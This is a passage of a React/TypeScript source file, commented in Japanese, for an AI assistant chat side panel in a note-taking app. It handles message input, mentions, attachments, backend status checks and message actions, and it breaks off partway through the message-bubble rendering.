// AI アシスタント サイドパネル
// 右パネルの Chat タブに表示される継続対話 UI

import { useDockAvoid } from "../note-tools/NoteToolsDock";
import { hiddenKnowledgeKinds } from "../settings/store";
import { Fragment, useCallback, useEffect, useMemo, useRef, useState, type ReactNode } from "react";
import { Bot, Paperclip, BookPlus, BookMarked, Send, Square, Trash2, FileDown, FilePlus, List, Replace, AlertCircle, X, AtSign, Info, Lightbulb, Sparkles, Loader2, Check, Pencil, RotateCcw, GitFork, FileText, ClipboardList, Link as LinkIcon } from "lucide-react";
import { GatedMarkdownImage } from "./gated-markdown-image";
import { CitationMark, CitationReferences, type CitationTarget } from "./citation-marks";
import { requestPeekPassage, type PassageTarget } from "../index-table/peek-passage-focus";
import { AiExcludedSourcesNote } from "../source-trust/ExcludedSourcesNote";
import { isSourceRefTrusted } from "../source-trust/ai-gate";
import ReactMarkdown, { type Components } from "react-markdown";
import remarkGfm from "remark-gfm";
import { rehypeSupSub } from "./rehype-sup-sub";
import { markCjkBold, remarkStripCjkBoldMarks } from "./cjk-bold";
import { prepareAnswerCitations, type CitationMarkInfo } from "./answer-citations";
import { CITATION_TAG, rehypeCitationMarks } from "./rehype-citation-marks";
import { Button } from "@ui/button";
import { Textarea } from "@ui/form-field";
import { useImeEnterGuard } from "../../hooks/use-ime-enter-guard";
import { useAiAssistant, type AiErrorInfo } from "./store";
import { ChatFailureNotice } from "../standalone-chat/ChatFailureNotice";
import { classifyChatFailure } from "../standalone-chat/chat-failure";
import { ThinkingIndicator, ToolStepsDetails } from "./agent-progress";
import { PythonAskChip, PythonAskSent, type PythonAskTarget } from "./python-ask";
import { EditProposalList } from "./edit-proposal/EditProposalList";
import { McpAppPanel } from "../mcp-apps/McpAppPanel";
import { KeepPanelButton } from "../mcp-apps/KeepPanelButton";
import { ChatMermaid } from "../diagram/ChatMermaid";
import { ChatHtmlPreview, type HtmlDraftHandlers, type HtmlReplaceHandlers, type KeepHtmlKind } from "../html-preview/ChatHtmlPreview";
import { htmlSourceFromPreChildren } from "../html-preview/html-preview";
import { ChatPythonKeep, pythonSourceFromPreChildren, type KeepPythonKind } from "../python-block/ChatPythonKeep";
import { pythonFencesOf } from "../../blocks/python/draft";
import { htmlFencesOf } from "../../blocks/mcp-app/draft";
import { firstHeadingOf, mermaidSourceFromPreChildren } from "../diagram/chat-mermaid";
import { composeIntoInput } from "../mcp-apps/panel-message";
import { validChatAppPanels } from "../mcp-apps/valid-panel";
import { stripAttachmentSuffix } from "./attachment-suffix";
import { getSourceTitleToRefMap } from "../wiki/retriever";
// 共有エントリの引用は Library で開く。開き先はアプリ単位のコールバックなので props は増やさない
import { hasSharedEntryOpenCallback, openSharedEntry } from "../../blocks/shared-citation/callbacks";
import { fetchModels } from "./api";
import { ensureSidecar, getSidecarState, subscribeSidecarState } from "../../lib/sidecar";
import { AiBackendDiagnostic } from "./AiBackendDiagnostic";
import { formatDateTime } from "../../lib/format-datetime";
import { linearRegExp, taggedSpanStarts } from "../../lib/linear-scan";
import { t as tStatic, useT } from "../../i18n";
import { VerbButtons } from "./VerbButtons";
import { formatShortcut } from "../../lib/shortcut-label";
import { isTouchDevice } from "../../lib/touch-device";
import { VoiceInputButton } from "../voice-input/VoiceInputButton";
import { appendVoiceText } from "../voice-input/clean-text";
import { GroundingScopeChip } from "../composer/GroundingScopeChip";
import { WebSearchMissingHint } from "../composer/WebSearchMissingHint";
import { useWebSearchAvailability } from "../composer/use-web-search-availability";
import { DEFAULT_GROUNDING_SCOPE, type GroundingScope } from "../../lib/grounding-scope";
import type { ChatAppPanel, ChatMessage, ScopeChat } from "../../lib/document-types";
import type { GraphiumIndex } from "../navigation/index-file";
import type { KnowledgeCandidate } from "../composer/verb-suggestion-doc";
import {
  ChatImageAttachButton,
  ChatImageDropOverlay,
  ChatImageNotices,
  ChatMessageImages,
  PendingChatImageStrip,
  UploadingChatFileChips,
  useChatImageInput,
  useChatModelAcceptsImages,
  type PendingChatImage,
} from "../chat-images";
import { ChatMentionMenu, useChatMention } from "./chat-mention";
import type { MediaIndex, MediaIndexEntry } from "../asset-browser/media-index";

/** チャットに添付されたノート、または素材（PDF/URL）の参照 */
export type AttachedNote = {
  id: string;
  title: string;
  isWiki?: boolean;
  /** "asset" のとき id は素材の fileId を指す（省略時はノート）。 */
  kind?: "asset";
  /** 素材の MediaType（kind==="asset" のとき）。チップのアイコン表示と本文解決に使う。 */
  assetType?: string;
  /** 自作の HTML の素材を、中身ごと AI に渡す添付（「AI に直してもらう」だけが立てる） */
  htmlSource?: boolean;
};

/** 送る前の書きかけ。タブを替えて戻ったときに、そのまま続きを書けるように預ける */
type PanelDraft = {
  input: string;
  attachedNotes: AttachedNote[];
  images: PendingChatImage[];
  scope: GroundingScope;
};

/** 送信の添え物。画像も Python ブロックの頼みも無ければ undefined */
function submitOptsOf(refs: ChatMessage["images"], ask?: { blockId: string; context?: string }) {
  const images = refs && refs.length > 0 ? { refs } : undefined;
  // 保存された発言の印は、届け先のブロックが読めるものだけ使う
  const pythonAsk = ask?.blockId ? ask : undefined;
  if (!images && !pythonAsk) return undefined;
  return { ...(images ? { images } : {}), ...(pythonAsk ? { pythonAsk } : {}) };
}

export type AiAssistantPanelProps = {
  /** AI にメッセージを送信する。rewindIndex 指定時はその位置以降を破棄して再実行する */
  onSubmit: (
    question: string,
    attachedNotes?: AttachedNote[],
    scope?: GroundingScope,
    rewindIndex?: number,
    /** 添える画像の参照（入力欄が送る直前に保存したもの、または送り直す元メッセージのもの） */
    opts?: { images?: { refs?: ChatMessage["images"] }; pythonAsk?: { blockId: string; context?: string } },
  ) => void;
  /** 実行中の AI 応答を中断する（Stop ボタン）。未指定なら停止 UI は出さない */
  onStop?: () => void;
  /** 指定メッセージまで（含む）を引き継いだ新チャットに分岐する */
  onForkChat?: (index: number) => void;
  /** AI 回答をスコープ内にブロックとして挿入する（名前を書庫に寄せる間は Promise が待つ） */
  onInsertToScope?: (markdown: string) => void | Promise<void>;
  /** AI 回答で対象ブロックを置換する（同上） */
  onReplaceBlocks?: (markdown: string) => void | Promise<void>;
  /** 別ノートとして派生する（従来の buildAiDerivedDocument 動作） */
  onDeriveNote?: (question: string, answer: string) => void | Promise<void>;
  /** 回答の提案から計画ノート（振る条件の表）と行ごとの工程ノートを作る */
  onCreatePlanNote?: (question: string, answer: string) => void;
  /**
   * この回答をナレッジ層に「回答（answer）」ページとして書き戻す（トピックと同じ出典つき
   * ページ。保守 = 改訂・点検の対象化は別 PR）。成功したら新規ページの id を返す
   * （呼び出し元がトーストの「開く」導線に使う）。共有ノート・素材のチャットには渡さない。
   */
  onSaveAsAnswer?: (question: string, answer: string) => Promise<string | null>;
  /** チャット内容を Knowledge に追加する */
  onIngestChat?: (messages: ChatMessage[]) => void;
  /** AI 回答を ingester / atomizer に通して 知見(claim) + 洞察(atom) の**候補**を生成する
   *  （Loop M2 改）。押すまで何が出るか見えない問題を解消するため、候補を出してから
   *  ユーザーが選んで保存する。砂時計の首＝人間の選択は維持。
   *  onClaimsReady: 知見候補ができた時点で即呼ぶ（プログレッシブ表示。洞察は後から戻り値に追加）。 */
  onGenerateKnowledgeCandidates?: (
    answer: string,
    onClaimsReady?: (claims: KnowledgeCandidate[]) => void,
  ) => Promise<KnowledgeCandidate[]>;
  /** 選択された候補を保存する（候補ごとに 1 ノート）。 */
  onAdoptKnowledgeCandidates?: (candidates: KnowledgeCandidate[]) => Promise<void>;
  /** ノート/Wiki インデックス（@ メンション候補用） */
  noteIndex?: GraphiumIndex | null;
  /** Wiki ノートを開く（[Source: "title"] 引用クリック時の遷移先） */
  onOpenWiki?: (wikiId: string) => void;
  /** 通常ノートを開く（横断検索で注入したノート本文の断片を引用したとき）。未指定ならリンク化しない */
  onOpenNote?: (noteId: string) => void;
  /** 素材を開く（横断検索で注入した素材テキストの断片を引用したとき）。未指定ならリンク化しない */
  onOpenAsset?: (fileId: string) => void;
  /** チャットに描いたパネルを、このノートの末尾にブロックとして残す（渡さない画面では「ノートに残す」を出さない） */
  onKeepAppPanel?: (panel: ChatAppPanel) => Promise<void>;
  /** 回答の中の Mermaid の図を、このノートの末尾にブロックとして残す（渡さない画面では「図をノートに残す」を出さない） */
  onKeepDiagram?: (source: string, title: string | null) => Promise<void>;
  /** 回答の中の ```html を動かして見たあと、このノートの末尾にブロックとして残す（渡さない画面では「ノートに残す」を出さない） */
  onKeepHtml?: (source: string, title: string | null) => Promise<void>;
  /** 回答の中の ```python を、Python ブロックとしてノートに入れる（入れても動かさない。渡さない画面では出さない） */
  onKeepPython?: (code: string) => Promise<void>;
  /**
   * 外部（素材の右パネル「AI に聞く」）から添付を注入する。値が変わるたびに
   * attachedNotes へ取り込み、onPendingAttachmentConsumed で親に消費を通知する。
   */
  pendingAttachment?: AttachedNote | null;
  onPendingAttachmentConsumed?: () => void;
  /** ノートの同じ名前のカスタムブロックを、回答の HTML で置き換える（ノートの横のチャットだけが渡す） */
  htmlReplace?: HtmlReplaceHandlers;
  /** ブロックへ届けた下書きの口（ノートの横のチャットだけが渡す） */
  htmlDraft?: HtmlDraftHandlers;
  /**
   * 外部（カスタムブロックの「チャットで頼む」）から入力欄に書き出しの文を入れる。送信はしない。
   * 入力欄に文字があれば上書きせず、空のときだけ入れる。入れたら onPendingDraftConsumed で親に消費を通知する
   */
  pendingDraft?: string | null;
  /** Python ブロックの「AI に頼む」の札。付いている間に送ると、そのブロックの頼みになる（ノートの横のチャットだけが渡す） */
  pythonAsk?: PythonAskTarget;
  onPendingDraftConsumed?: () => void;
  /** 外部（空ノートの「AI に頼む」）から入力欄にカーソルを置く。置いたら onPendingFocusConsumed で親に消費を通知する */
  pendingFocus?: boolean;
  onPendingFocusConsumed?: () => void;
  /**
   * このノートが引用している知見・洞察の件数。1 以上で、空のチャットに
   * 「引用について AI に聞く」ボタン（矛盾を探す など）を出す（onVerb も渡したときだけ）
   */
  citationCount?: number;
  /** 「引用について AI に聞く」ボタンが押された。プロンプトを新しいチャットとして送る */
  onVerb?: (prompt: string) => void;
  /**
   * 素材の索引。渡すと @ の候補にノート・ナレッジのほかに素材（PDF・Word・Excel・PowerPoint・データ・URL）も出る。
   * 渡さない画面（素材の右パネル・共有ノートのチャット）は、これまでどおりノートだけ
   */
  mediaIndex?: MediaIndex | null;
  /**
   * 入力欄に落とした・ボタンで選んだ文書（PDF・Word など）を素材に入れる。渡すと、入れた素材をこのチャットに
   * 添える（同じ中身が既にあれば登録し直さない）。渡さない画面は、これまでどおり画像だけ受ける
   */
  onUploadAsset?: (file: File) => Promise<{ fileId: string; entry: MediaIndexEntry }>;
  /** 画像の添付（ボタン・貼り付け・ドロップ）を受けるか。渡した画像を AI に送らない画面は false にする */
  acceptsImages?: boolean;
  /** 参照する範囲の切り替えを出すか。選んでも使わない画面は false にする */
  showScope?: boolean;
};

/**
 * ノートのチャットの失敗の見せ方。ノートに紐づかないチャットと同じ部品（理由 1 行・くわしく・ボタン 1 つ）。
 * 同じ言葉で見つかった記録の一覧は、右パネルでは出さない。
 * コードがあれば localizeAiError 済みの文言（error）を 1 行目に、無ければ種類ごとの文言を出す。
 * info が無い失敗（エディタの準備前など固定の文）は、その文をそのまま 1 行目にする。
 */
export function AiChatFailure({
  error,
  info,
  onRetry,
}: {
  error: string;
  info?: AiErrorInfo | null;
  onRetry?: () => void;
}) {
  const kind = classifyChatFailure({ code: info?.code, message: info?.raw ?? error });
  return (
    <ChatFailureNotice
      kind={kind}
      title={info && !info.code ? undefined : error}
      raw={info?.raw}
      onRetry={onRetry}
      onOpenAiSettings={() =>
        window.dispatchEvent(new CustomEvent("graphium-open-settings", { detail: { tab: "ai" } }))
      }
    />
  );
}

export function AiAssistantPanel({
  onSubmit,
  onStop,
  onForkChat,
  onInsertToScope,
  onReplaceBlocks,
  onDeriveNote,
  onCreatePlanNote,
  onSaveAsAnswer,
  onIngestChat,
  onGenerateKnowledgeCandidates,
  onAdoptKnowledgeCandidates,
  noteIndex,
  onOpenWiki,
  onOpenNote,
  onOpenAsset,
  onKeepAppPanel,
  onKeepDiagram,
  onKeepHtml,
  onKeepPython,
  pendingAttachment,
  onPendingAttachmentConsumed,
  htmlReplace,
  htmlDraft,
  pendingDraft,
  onPendingDraftConsumed,
  pythonAsk,
  pendingFocus,
  onPendingFocusConsumed,
  citationCount,
  onVerb,
  mediaIndex,
  onUploadAsset,
  acceptsImages = true,
  showScope = true,
}: AiAssistantPanelProps) {
  const {
    messages, loading, error, errorInfo, parkChat,
    chats, selectChat, sourceBlockIds, quotedMarkdown, activeChatId, panelDraftRef,
  } = useAiAssistant();
  // 前に開いていたときの書きかけ（右側のタブを替えるとこのパネルは外れる）
  const [savedDraft] = useState(() => panelDraftRef.current as PanelDraft | null);
  const t = useT();
  const [input, setInput] = useState(savedDraft?.input ?? "");
  // "connected" = バックエンド接続済み＆モデルあり
  // "no-models" = バックエンド接続済みだがモデル未登録
  // "no-backend" = バックエンドに接続できない（GitHub Pages 等）
  // null = チェック中
  const [aiStatus, setAiStatus] = useState<"connected" | "no-models" | "no-backend" | null>(null);
  // sourceBlockIds がある = openChat で起動された → 新規チャット画面
  // sourceBlockIds が空 + chats あり = 一覧表示
  const [showChatList, setShowChatList] = useState(
    // 書きかけがあれば、それが見える会話の画面から始める
    sourceBlockIds.length === 0 && chats.length > 0 && !savedDraft?.input.trim() && !savedDraft?.images.length
  );
  const messagesEndRef = useRef<HTMLDivElement>(null);
  const textareaRef = useRef<HTMLTextAreaElement>(null);
  const dockAvoidRef = useDockAvoid();
  // IME 確定 Enter 判定（WebKit のイベント順対応。lib/ime-enter.ts 参照）
  const { compositionHandlers, isImeKey } = useImeEnterGuard();

  // 引用クリックの振り分け（Wiki / ノート / 素材）。組み立て自体はスタンドアロンチャットと
  // 共有する（useSourceLinks）。ここでの依存・挙動は従来と同一。
  const sourceLinks = useSourceLinks(noteIndex, messages.length, onOpenWiki, onOpenNote, onOpenAsset);

  // @ メンション機能
  const [attachedNotes, setAttachedNotes] = useState<AttachedNote[]>(savedDraft?.attachedNotes ?? []);
  // 入力欄に添える画像（貼り付け・ドロップ・ボタン）。ノートなしのチャットと同じ部品
  // 文書を素材に入れたら、入れた素材をこのチャットの添付に足す（同じ素材は 1 つだけ）
  const documents = useMemo(
    () =>
      onUploadAsset
        ? {
            upload: onUploadAsset,
            // パネルはノートごとに作り直され、添付もパネルの中の state なので、添える先は 1 つだけ
            targetKey: "panel",
            onAttached: (a: { fileId: string; name: string; type: string }) =>
              setAttachedNotes((prev) =>
                prev.some((n) => n.id === a.fileId)
                  ? prev
                  : [...prev, { id: a.fileId, title: a.name, kind: "asset" as const, assetType: a.type }],
              ),
          }
        : undefined,
    [onUploadAsset],
  );
  const imageInput = useChatImageInput({ disabled: loading, documents, initialImages: savedDraft?.images });
  const imagesAccepted = useChatModelAcceptsImages(imageInput.images.length > 0);
  // grounding スコープ（外部参照/内部参照/ノート内参照）。Composer と共通のチップで切り替える。
  const [scope, setScope] = useState<GroundingScope>(savedDraft?.scope ?? DEFAULT_GROUNDING_SCOPE);
  const { images: pendingImages } = imageInput;
  useEffect(() => {
    panelDraftRef.current = { input, attachedNotes, images: pendingImages, scope } satisfies PanelDraft;
  }, [panelDraftRef, input, attachedNotes, pendingImages, scope]);
  // 頼む先の Python ブロックが消えていて送らなかった（書き直すか、次に送るまで出す）
  const [pythonAskGone, setPythonAskGone] = useState(false);
  const pythonAskRef = useRef(pythonAsk);
  pythonAskRef.current = pythonAsk;
  // 別のブロックから頼み直した・会話を替えたら、前の知らせは出さない
  const pythonAskBlockId = pythonAsk?.blockId;
  useEffect(() => {
    if (pythonAskBlockId) setPythonAskGone(false);
  }, [pythonAskBlockId]);
  useEffect(() => setPythonAskGone(false), [activeChatId]);
  // 外部参照を選んだのに Web 検索手段（サブスクモデル/検索 MCP）が無い構成なら警告を出す。
  // × で閉じたらこのマウント中は再表示しない（構成を直せば条件ごと消える）。
  const webSearch = useWebSearchAvailability(scope === "external");
  const [webSearchHintDismissed, setWebSearchHintDismissed] = useState(false);
  const mentionAttachedIds = useMemo(() => new Set(attachedNotes.map((n) => n.id)), [attachedNotes]);
  // 候補の計算・@query の切り出しと除去・選択の移動はノートなしのチャットと共通（chat-mention.tsx）
  const mention = useChatMention({
    noteIndex,
    mediaIndex,
    attachedIds: mentionAttachedIds,
    hiddenKinds: hiddenKnowledgeKinds(),
    input,
    setInput,
    textareaRef,
    onPick: (s) =>
      setAttachedNotes((prev) => [
        ...prev,
        s.source === "asset"
          ? { id: s.id, title: s.title, kind: "asset", assetType: s.assetType }
          : { id: s.id, title: s.title, isWiki: s.isWiki },
      ]),
  });

  // バックエンド接続 + モデル登録状態をチェック（sidecar 死亡時は自動復旧を試みる）
  useEffect(() => {
    let cancelled = false;
    const check = async () => {
      // Web モード: まず localStorage のモデルを見る。無くても、セルフホストではサーバー側の
      // 登録だけで動くので、サーバーの一覧も見る（note-app の checkAiReadiness と同じ数え方）
      const { isTauri } = await import("../../lib/platform");
      if (!isTauri()) {
        const { getLLMModels } = await import("../settings/store");
        const localModels = getLLMModels();
        let hasModels = localModels.length > 0;
        if (!hasModels) {
          try {
            hasModels = (await fetchModels()).models.length > 0;
          } catch { /* サーバーの無い配布先。未登録として扱う */ }
        }
        if (!cancelled) setAiStatus(hasModels ? "connected" : "no-models");
        return;
      }

      try {
        const res = await fetchModels();
        if (!cancelled) setAiStatus(res.models.length > 0 ? "connected" : "no-models");
      } catch {
        // sidecar が死んでいたら再起動を試みる
        const recovered = await ensureSidecar();
        if (recovered) {
          try {
            const res = await fetchModels();
            if (!cancelled) setAiStatus(res.models.length > 0 ? "connected" : "no-models");
            return;
          } catch { /* 復旧後も失敗 */ }
        }
        if (!cancelled) setAiStatus("no-backend");
      }
    };
    check();

    // マウント時チェックは 1 回きりのため、その瞬間に sidecar が未準備だと
    // "no-backend" に固定されたままになる（自動更新直後のリロードで発生）。
    // sidecar が ready に遷移したら再チェックして自動復帰させる。
    // 「バックエンドを再起動」（restartSidecar）成功時もこの購読が拾う。
    // ready→ready の同値通知では発火させない（check 内 ensureSidecar の
    // setState(ready) と往復して無限ループするのを防ぐ）。
    let prevStatus = getSidecarState().status;
    const unsubscribe = subscribeSidecarState((s) => {
      const was = prevStatus;
      prevStatus = s.status;
      if (s.status === "ready" && was !== "ready") void check();
    });
    return () => {
      cancelled = true;
      unsubscribe();
    };
  }, []);

  // 新しいメッセージが追加されたら自動スクロール
  useEffect(() => {
    messagesEndRef.current?.scrollIntoView({ behavior: "smooth" });
  }, [messages]);

  // メッセージが追加されたら会話ビューに戻す。
  // Cmd+K Composer からの送信のように、チャット一覧を表示中でも外部からメッセージが
  // 追加される経路があるため、messages が 0→N に変化したら showChatList を下ろす。
  useEffect(() => {
    if (messages.length > 0) setShowChatList(false);
  }, [messages.length]);

  // 素材の右パネル「AI に聞く」からの添付注入。重複は id で防ぐ。
  useEffect(() => {
    if (!pendingAttachment) return;
    setAttachedNotes((prev) =>
      prev.some((n) => n.id === pendingAttachment.id) ? prev : [...prev, pendingAttachment],
    );
    onPendingAttachmentConsumed?.();
  }, [pendingAttachment, onPendingAttachmentConsumed]);

  // カスタムブロックの「チャットで頼む」からの書き出しの文。空のときだけ入れて、送らずに入力欄へフォーカスする
  useEffect(() => {
    if (!pendingDraft) return;
    setInput((cur) => (cur.trim() === "" ? pendingDraft : cur));
    // チャット一覧を見ているときは入力欄が無いので、一覧を閉じて今のチャットの入力欄を出す
    setShowChatList(false);
    requestAnimationFrame(() => {
      const el = textareaRef.current;
      if (!el) return;
      el.focus();
      el.setSelectionRange(el.value.length, el.value.length);
    });
    onPendingDraftConsumed?.();
  }, [pendingDraft, onPendingDraftConsumed]);

  // 空ノートの「AI に頼む」: 会話の画面にして入力欄にカーソルを置く
  useEffect(() => {
    if (!pendingFocus) return;
    setShowChatList(false);
    requestAnimationFrame(() => textareaRef.current?.focus());
    onPendingFocusConsumed?.();
  }, [pendingFocus, onPendingFocusConsumed]);

  const openAiSettings = useCallback(() => {
    window.dispatchEvent(new CustomEvent("graphium-open-settings", { detail: { tab: "ai" } }));
  }, []);

  const handleSubmit = useCallback(async () => {
    const trimmed = input.trim();
    if (!trimmed || loading || imageInput.busy) return;
    // モデル未登録なら送信せず設定へ誘導する（生の 400 / 接続エラーを UI に出さない）。
    if (aiStatus === "no-models") { openAiSettings(); return; }
    if (aiStatus === "no-backend") return; // 診断バナーが既に出ている
    // 頼む先のブロックが消えていたら、文を残したまま札だけ外す（黙ってふつうの質問として送らない）
    if (pythonAsk && !pythonAsk.read(pythonAsk.blockId)) {
      pythonAsk.onRemove();
      setPythonAskGone(true);
      return;
    }
    setPythonAskGone(false);
    // 画像は送る前に保存する。失敗したら文章も画像も入力欄に残す（エラーは入力欄の上に出る）
    const refs = await imageInput.commit();
    if (refs === null) return;
    setInput("");
    // 画像の保存を待つ間に札を外した・付け替えたときは、いまの札に従う。札を外すのは送る側（断られたら残す）
    const ask = pythonAskRef.current;
    onSubmit(
      trimmed,
      attachedNotes.length > 0 ? attachedNotes : undefined,
      scope,
      undefined,
      submitOptsOf(refs, ask && { blockId: ask.blockId }),
    );
    setAttachedNotes([]);
    imageInput.clear();
    mention.close();
  }, [input, loading, onSubmit, attachedNotes, scope, aiStatus, openAiSettings, imageInput, mention.close, pythonAsk]);

  const handleKeyDown = useCallback(
    (e: React.KeyboardEvent) => {
      // IME 変換中・確定直後のキーはアプリ操作として扱わない（矢印は IME の
      // 候補選択、Enter/Tab は変換確定）。isComposing だけでは WKWebView の
      // compositionend → keydown(13) 順を取りこぼすため、共通ガードで判定する。
      if (isImeKey(e)) return;
      // メンションメニューが開いている場合（↑↓・Enter・Tab・Esc）
      if (mention.onKeyDown(e)) return;
      if (e.key === "Enter" && (e.metaKey || e.ctrlKey)) {
        e.preventDefault();
        void handleSubmit();
      }
    },
    [handleSubmit, mention.onKeyDown, isImeKey],
  );

  // テキスト入力時の @ 検出
  // 声の入力: 空ならそのまま、あれば空白でつないで末尾に足す。入れたら欄に戻してカーソルを末尾へ（送信はしない）
  const handleVoiceText = useCallback((text: string) => {
    setInput((cur) => appendVoiceText(cur, text));
    requestAnimationFrame(() => {
      const el = textareaRef.current;
      if (!el) return;
      el.focus();
      el.setSelectionRange(el.value.length, el.value.length);
    });
  }, []);

  // MCP Apps のパネルの「チャットで続ける」: 入力欄（input）に入れるだけで送らない。入れたらフォーカスを移す
  const handleComposeFromPanel = useCallback((text: string) => {
    setInput((cur) => composeIntoInput(cur, text));
    requestAnimationFrame(() => {
      const el = textareaRef.current;
      if (!el) return;
      el.focus();
      el.setSelectionRange(el.value.length, el.value.length);
    });
  }, []);

  const handleInputChange = useCallback(
    (e: React.ChangeEvent<HTMLTextAreaElement>) => {
      const value = e.target.value;
      setInput(value);
      setPythonAskGone(false);

      mention.onTextChange(value, e.target.selectionStart);
    },
    [mention.onTextChange],
  );

  const handleSelectChat = useCallback(
    (chatId: string) => {
      selectChat(chatId);
      setShowChatList(false);
    },
    [selectChat],
  );

  // 引用元ブロックがある → 置換ボタンを表示
  const canReplace = sourceBlockIds.length > 0 && !!onReplaceBlocks;

  // 診断 UI 手動展開（接続できているように見えても、検証者が
  // バックエンド情報をコピーできる経路を用意しておく）
  const [showManualDiag, setShowManualDiag] = useState(false);
  const aiStatusForCtx = aiStatus;
  const buildDiagContext = useCallback(
    () => `aiStatus=${aiStatusForCtx ?? "checking"}`,
    [aiStatusForCtx],
  );

  // 低い画面（警告バナー + 入力欄で高さが尽きる）では、空状態のメッセージ領域にだけ下限（min-h）を
  // 付け、足りない分はパネル全体を縦にスクロールさせる。会話があるときは下限を付けず、今までどおり
  // メッセージ領域だけが縮んで入力欄は見え続ける。下限が無いと、空状態の案内が警告バナーと
  // 入力欄の間で切れる（高さ 440px・パネル幅 300px で実測）
  return (
    <div className="flex flex-col h-full overflow-y-auto">
      {/* 操作の列。見出しは載せる側（右パネル）が持つ */}
      <div className="px-3 py-1 border-b border-border flex items-center shrink-0">
        <div className="gph-answer-actions ml-auto flex items-center gap-1">
          {chats.length > 0 && !showChatList && (
            <button
              onClick={() => { parkChat(); setShowChatList(true); }}
              data-tooltip={t("aiChat.history")}
              aria-label={t("aiChat.history")}
              className="p-1 rounded text-muted-foreground hover:text-foreground hover:bg-muted transition-colors"
            >
              <List size={12} />
            </button>
          )}
          {messages.length > 0 && onIngestChat && (
            <button
              onClick={() => onIngestChat(messages)}
              data-tooltip={t("knowledge.addToKnowledge")}
              aria-label={t("knowledge.addToKnowledge")}
              className="p-1 rounded text-muted-foreground hover:text-primary hover:bg-primary/10 transition-colors"
            >
              <BookPlus size={12} />
            </button>
          )}
          {messages.length > 0 && (
            <button
              onClick={() => { parkChat(); setShowChatList(true); }}
              data-tooltip={t("aiChat.clearChat")}
              aria-label={t("aiChat.clearChat")}
              className="p-1 rounded text-muted-foreground hover:text-foreground hover:bg-muted transition-colors"
            >
              <Trash2 size={12} />
            </button>
          )}
          {/* 診断 UI を任意のタイミングで開ける入口（接続成功時にも検証情報を吸い出せる） */}
          <button
            onClick={() => setShowManualDiag((v) => !v)}
            data-tooltip={t("aiChat.diagnostics")}
            aria-label={t("aiChat.diagnostics")}
            className={`p-1 rounded transition-colors ${
              showManualDiag
                ? "bg-muted text-foreground"
                : "text-muted-foreground hover:text-foreground hover:bg-muted"
            }`}
          >
            <Info size={12} />
          </button>
        </div>
      </div>

      {/* ヘッダーの (i) からいつでも開ける診断 UI */}
      {showManualDiag && (
        <AiBackendDiagnostic
          variant="manual"
          onClose={() => setShowManualDiag(false)}
          onRecovered={(next) => setAiStatus(next)}
          extraContext={buildDiagContext}
        />
      )}

      {/* AI 利用不可バナー（sidecar 起動失敗時は診断 UI を自動表示） */}
      {aiStatus === "no-backend" && !showManualDiag && (
        <AiBackendDiagnostic
          onRecovered={(next) => setAiStatus(next)}
          extraContext={buildDiagContext}
        />
      )}
      {aiStatus === "no-models" && (
        <div className="px-3 py-2.5 border-b border-amber-200 bg-amber-50 dark:bg-amber-950/20 dark:border-amber-800">
          <div className="flex items-start gap-2 text-xs text-amber-700 dark:text-amber-400">
            <AlertCircle size={14} className="mt-0.5 shrink-0" />
            <span>{t("settings.aiNotConfigured")}</span>
          </div>
          <button
            onClick={openAiSettings}
            className="mt-2 ml-6 text-xs font-medium text-amber-800 underline underline-offset-2 hover:no-underline dark:text-amber-300"
          >
            {t("settings.aiSetupCta")}
          </button>
        </div>
      )}

      {/* 引用表示（会話開始後も「何を引用したか」が分かるように残す） */}
      {quotedMarkdown && !showChatList && (
        <div className="px-3 py-2 border-b border-border">
          <div className="text-xs text-muted-foreground mb-1">{t("aiChat.quote")}</div>
          <div className="bg-muted/50 rounded p-2 text-xs text-foreground/70 max-h-20 overflow-y-auto whitespace-pre-wrap font-mono leading-relaxed">
            {quotedMarkdown}
          </div>
        </div>
      )}

      {/* チャット一覧 */}
      {showChatList ? (
        <ChatListView
          chats={chats}
          onSelect={handleSelectChat}
          onNewChat={() => setShowChatList(false)}
        />
      ) : (
        <>
          {/* メッセージ一覧 */}
          <div className={`flex-1 overflow-y-auto px-3 py-2 space-y-3${messages.length === 0 ? " min-h-[72px]" : ""}`}>
            {messages.length === 0 && !loading && (
              // 高さが低い画面（560px 以下）では上下の余白を詰める。送信キーの案内は入力欄の下（aiChat.sendHint）にある
              <div className="text-xs text-muted-foreground text-center py-8 [@media(max-height:560px)]:py-2">
                {t("aiChat.helpText")}
              </div>
            )}
            {/* 選んだ文から始めたチャットでは出さない（上の「引用: 選んだ文」と、ページの引用を問うボタンが紛れる） */}
            {messages.length === 0 && !loading && !quotedMarkdown && onVerb && (citationCount ?? 0) > 0 && (
              <VerbButtons citationCount={citationCount ?? 0} onPick={(prompt) => onVerb(prompt)} />
            )}
            {messages.map((msg, i) => (
              <ChatBubble
                key={i}
                message={msg}
                busy={loading}
                onInsert={onInsertToScope}
                onComposeMessage={handleComposeFromPanel}
                onKeepAppPanel={onKeepAppPanel}
                onKeepDiagram={onKeepDiagram}
                onKeepHtml={onKeepHtml}
                onKeepPython={onKeepPython}
                htmlReplace={htmlReplace}
                htmlDraft={htmlDraft}
                streaming={loading && i === messages.length - 1}
                onReplace={canReplace ? onReplaceBlocks : undefined}
                onEditResend={
                  msg.role === "user"
                    ? (newText) => onSubmit(newText, msg.attachments, scope, i, submitOptsOf(msg.images, msg.pythonAsk))
                    : undefined
                }
                onRegenerate={
                  msg.role === "assistant" && messages[i - 1]?.role === "user"
                    ? () => {
                        // 元の質問文（添付サフィックス除去済み）と添付参照で再実行。
                        // 添付の中身は handleAiChatSubmit が再展開する。
                        const prev = messages[i - 1];
                        const question = prev.attachments?.length
                          ? stripAttachmentSuffix(prev.content)
                          : prev.content;
                        onSubmit(question, prev.attachments, scope, i - 1, submitOptsOf(prev.images, prev.pythonAsk));
                      }
                    : undefined
                }
                onFork={
                  onForkChat && msg.role === "assistant"
                    ? () => onForkChat(i)
                    : undefined
                }
                onDerive={
                  onDeriveNote && i > 0 && msg.role === "assistant"
                    ? () => {
                        const userMsg = messages[i - 1];
                        if (userMsg?.role === "user") {
                          return onDeriveNote(userMsg.content, msg.content);
                        }
                      }
                    : undefined
                }
                onMakePlan={
                  onCreatePlanNote && i > 0 && msg.role === "assistant"
                    ? () => {
                        const userMsg = messages[i - 1];
                        if (userMsg?.role === "user") onCreatePlanNote(userMsg.content, msg.content);
                      }
                    : undefined
                }
                onSaveAsAnswer={
                  onSaveAsAnswer && i > 0 && msg.role === "assistant"
                    ? () => {
                        const userMsg = messages[i - 1];
                        return userMsg?.role === "user"
                          ? onSaveAsAnswer(userMsg.content, msg.content)
                          : Promise.resolve(null);
                      }
                    : undefined
                }
